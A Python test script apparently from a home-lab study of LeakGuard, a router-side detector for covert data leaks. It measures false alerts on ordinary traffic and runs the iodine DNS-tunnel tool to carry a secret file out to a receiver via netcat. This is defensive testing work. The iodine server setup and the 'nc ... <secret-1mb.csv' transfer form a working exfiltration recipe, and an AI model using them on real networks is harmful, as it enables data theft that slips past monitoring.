#!/usr/bin/env python3
"""More router tests, started from the Windows PC over SSH like run_router_lab.py.

    python run_router_extra.py --key <ssh key> normal
        Innocent traffic (normal_router.sh) with LeakGuard blocking on. A good result is 0 alerts.

    python run_router_extra.py --key <ssh key> ping
        One ordinary "ping" left running (8 minutes by default), blocking on. A good result is 0 alerts.

    python run_router_extra.py --key <ssh key> web
        Ordinary plain-HTTP traffic (normal_web.sh test: software updates, small websites, searches),
        blocking on. A good result is 0 alerts.

    python run_router_extra.py --key <ssh key> iodine
        The real DNS tunnel tool iodine carries secret-1mb.csv out, with LeakGuard only watching
        ("watch") and with it blocking ("block"), in iodine's two modes:
          dns  every packet is a real DNS query (iodine -r)
          raw  iodine's own packets on UDP port 53 (its default when it reaches the server directly)

The iodine server gets its own address (192.168.160.53) on the receiver, so receiver.py keeps running.
The address and the redirect rule are removed at the end. Saves to results/router/.
"""
import argparse
import csv
import json
import os
import re
import subprocess
import time

from run_router_lab import INSIDER, RECEIVER, ROUTER, START, STOP

SERVER, TUNNEL_IP, DOMAIN = "192.168.160.53", "10.53.53.1", "tunnel.lab"
RECEIVER_SSH = f"pugpugi@{RECEIVER}"
SERVER_UP = (f"sudo ip addr add {SERVER}/24 dev eth0; sudo nft 'table ip iodinelab {{ chain pre {{ type nat hook prerouting "
             f"priority dstnat; ip daddr {SERVER} udp dport 53 redirect to :5353; }}; }}'; "
             f"sudo sh -c 'iodined -4 -f -P labtest -n {SERVER} -p 5353 {TUNNEL_IP} {DOMAIN} </dev/null >/tmp/iodined.txt 2>&1 & "
             f"echo $! >/tmp/iodined.pid'; sleep 2; cat /tmp/iodined.txt")
SERVER_DOWN = (f"sudo kill $(cat /tmp/iodined.pid); sudo nft delete table ip iodinelab; "
               f"sudo ip addr del {SERVER}/24 dev eth0; sudo rm -f /tmp/iodined.*; ip -br -4 a show eth0")


def main():
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("test", choices=["normal", "ping", "web", "iodine"])
    ap.add_argument("--key", required=True)
    ap.add_argument("--repeat", type=int, default=3, help="iodine runs per setting")
    ap.add_argument("--pings", type=int, default=480, help="length of the ping test, one per second")
    ap.add_argument("--modes", nargs="+", default=["dns", "raw"], choices=["dns", "raw"])
    ap.add_argument("--seconds", type=int, default=25, help="how long each iodine transfer may take")
    ap.add_argument("--out", default="results/router")
    args = ap.parse_args()
    os.makedirs(args.out, exist_ok=True)

    def ssh(host, command, timeout=60):
        cmd = ["ssh", "-i", args.key, "-o", "BatchMode=yes", "-o", "IdentitiesOnly=yes", "-o", "ConnectTimeout=8",
               "-o", "ServerAliveInterval=15", host, command]
        return subprocess.run(cmd, capture_output=True, text=True, timeout=timeout, stdin=subprocess.DEVNULL).stdout

    def guard_on(block):
        out = ssh(ROUTER, START if block else START.replace("--block ", ""))
        if "watching" not in out or ("blocking ON" in out) != block:
            raise SystemExit(f"the guard did not start as asked: {out}")

    def guard_off(name):
        text, _, tail = ssh(ROUTER, STOP).partition("===NFT")
        counter, _, events = tail.partition("===CSV\n")
        text += f"packets dropped by the firewall: {sum(map(int, re.findall(r'counter packets ([0-9]+)', counter)))}\n"
        for suffix, content in (("guard.txt", text), ("events.csv", events)):
            with open(f"{args.out}/{name}_{suffix}", "w", newline="") as f:
                f.write(content)
        return text, [json.loads(line[6:]) for line in text.splitlines() if line.startswith("ALERT ")]

    def save(path, row):
        new = not os.path.exists(path)
        with open(path, "a", newline="") as f:
            writer = csv.DictWriter(f, fieldnames=row)
            if new:
                writer.writeheader()
            writer.writerow(row)

    if args.test != "iodine":
        command = {"normal": f"cd ~/covert-lab && bash normal_router.sh {RECEIVER} 2>&1",
                   "ping": f"ping -4 -c {args.pings} -W 1 1.1.1.1 2>&1 | tail -5",
                   "web": "cd ~/covert-lab && bash normal_web.sh test 2>&1"}[args.test]
        guard_on(True)
        output = ssh(INSIDER, command, 1500)
        text, alerts = guard_off(args.test)
        with open(f"{args.out}/{args.test}_traffic.txt", "w") as f:
            f.write(output)
        print(output, text, sep="\n")
        print(f"false alerts: {len(alerts)}")
        return

    print(ssh(RECEIVER_SSH, SERVER_UP))
    try:
        for mode, flag in ((m, {"dns": "-r", "raw": ""}[m]) for m in args.modes):
            for block in (False, True):
                for n in range(1, args.repeat + 1):
                    name = f"iodine-{mode}-{'block' if block else 'watch'}-r{n}"
                    ssh(RECEIVER_SSH, "rm -f /tmp/tunnel.bin; (timeout %d nc -l -p 9000 >/tmp/tunnel.bin </dev/null 2>/dev/null &) ; true"
                        % (args.seconds + 40))
                    guard_on(block)
                    client = ssh(INSIDER, (
                        f"cd ~/covert-lab; sudo sh -c 'iodine -4 -f {flag} -P labtest {SERVER} {DOMAIN} </dev/null >/tmp/iodine.txt 2>&1 & "
                        f"echo $! >/tmp/iodine.pid'; up=no; for i in $(seq 1 60); do ip -4 -br a show dns0 2>/dev/null | grep -q 10.53 "
                        f"&& up=yes && break; sleep 0.25; done; s=$(date +%s.%N); "
                        f"[ $up = yes ] && timeout {args.seconds} nc -q 1 {TUNNEL_IP} 9000 <secret-1mb.csv; "
                        f"e=$(date +%s.%N); sudo kill $(cat /tmp/iodine.pid) 2>/dev/null; echo \"TUNNEL $up $s $e\"; "
                        f"cat /tmp/iodine.txt; sudo rm -f /tmp/iodine.*"), args.seconds + 60)
                    got = int(ssh(RECEIVER_SSH, "sleep 1; stat -c %s /tmp/tunnel.bin; rm -f /tmp/tunnel.bin").strip() or 0)
                    text, alerts = guard_off(name)
                    up, start, end = re.search(r"TUNNEL (\w+) ([\d.]+) ([\d.]+)", client).groups()
                    first = alerts[0] if alerts else {}
                    counts = re.search(r"packets (\d+), events (\d+), unusual (\d+)", text)
                    used = "raw" if re.search(r"raw login.*OK", client, re.S | re.I) else "dns"
                    row = {"run": name, "mode": mode, "mode_really_used": used, "blocking": int(block), "tunnel_came_up": up, "bytes_received": got,
                           "bytes_total": 1025367, "transfer_s": round(float(end) - float(start), 2), "alerts": len(alerts),
                           "budget": first.get("budget", ""), "alert_after_s": first.get("seconds_since_first_unusual", ""),
                           "packets": counts[1], "events": counts[2], "unusual": counts[3],
                           "time": time.strftime("%Y-%m-%d %H:%M:%S")}
                    save(f"{args.out}/iodine_runs.csv", row)
                    with open(f"{args.out}/{name}_client.txt", "w") as f:
                        f.write(client)
                    print({k: v for k, v in row.items() if k not in ("bytes_total", "time")}, flush=True)
    finally:
        print(ssh(RECEIVER_SSH, SERVER_DOWN))


if __name__ == "__main__":
    main()
